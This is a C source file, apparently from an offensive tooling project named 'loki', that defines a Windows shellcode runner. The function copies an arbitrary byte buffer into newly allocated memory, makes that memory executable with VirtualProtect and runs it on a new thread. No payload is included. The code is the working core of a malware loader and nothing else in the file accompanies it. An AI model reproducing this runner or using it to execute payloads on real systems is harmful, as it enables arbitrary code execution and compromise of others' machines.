#include "loki/shellcode.h"

#include <windows.h>

#include <string.h>

#define LOKI_SHELLCODE_ERROR_NONE 0U
#define LOKI_SHELLCODE_ERROR_SIZE 1U
#define LOKI_SHELLCODE_ERROR_ALLOCATE 2U
#define LOKI_SHELLCODE_ERROR_PROTECT 5U
#define LOKI_SHELLCODE_ERROR_THREAD 6U

bool loki_shellcode_run_buffer(const uint8_t *code,
                                size_t length,
                                uint32_t *exit_code,
                                uint32_t *error_code)
{
    void *memory;
    DWORD old_protect = 0U;
    DWORD thread_exit = 0U;
    HANDLE thread;
    bool success = false;

    if (exit_code == NULL || error_code == NULL) {
        return false;
    }
    *exit_code = 0U;
    *error_code = LOKI_SHELLCODE_ERROR_NONE;
    if (code == NULL || length == 0U) {
        *error_code = LOKI_SHELLCODE_ERROR_SIZE;
        return false;
    }
    memory = VirtualAlloc(NULL, length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (memory == NULL) {
        *error_code = LOKI_SHELLCODE_ERROR_ALLOCATE;
        return false;
    }
    memcpy(memory, code, length);
    if (VirtualProtect(memory, length, PAGE_EXECUTE_READ, &old_protect) == FALSE) {
        *error_code = LOKI_SHELLCODE_ERROR_PROTECT;
        VirtualFree(memory, 0U, MEM_RELEASE);
        return false;
    }
    FlushInstructionCache(GetCurrentProcess(), memory, length);
    {
        LPTHREAD_START_ROUTINE start = NULL;
        if (sizeof(start) != sizeof(memory)) {
            *error_code = LOKI_SHELLCODE_ERROR_THREAD;
            VirtualFree(memory, 0U, MEM_RELEASE);
            return false;
        }
        memcpy(&start, &memory, sizeof(start));
        thread = CreateThread(NULL, 0U, start, NULL, 0U, NULL);
    }
    if (thread == NULL) {
        *error_code = LOKI_SHELLCODE_ERROR_THREAD;
        VirtualFree(memory, 0U, MEM_RELEASE);
        return false;
    }
    if (WaitForSingleObject(thread, INFINITE) == WAIT_OBJECT_0 &&
        GetExitCodeThread(thread, &thread_exit) != FALSE) {
        *exit_code = (uint32_t)thread_exit;
        success = true;
    } else {
        *error_code = LOKI_SHELLCODE_ERROR_THREAD;
    }
    CloseHandle(thread);
    VirtualFree(memory, 0U, MEM_RELEASE);
    return success;
}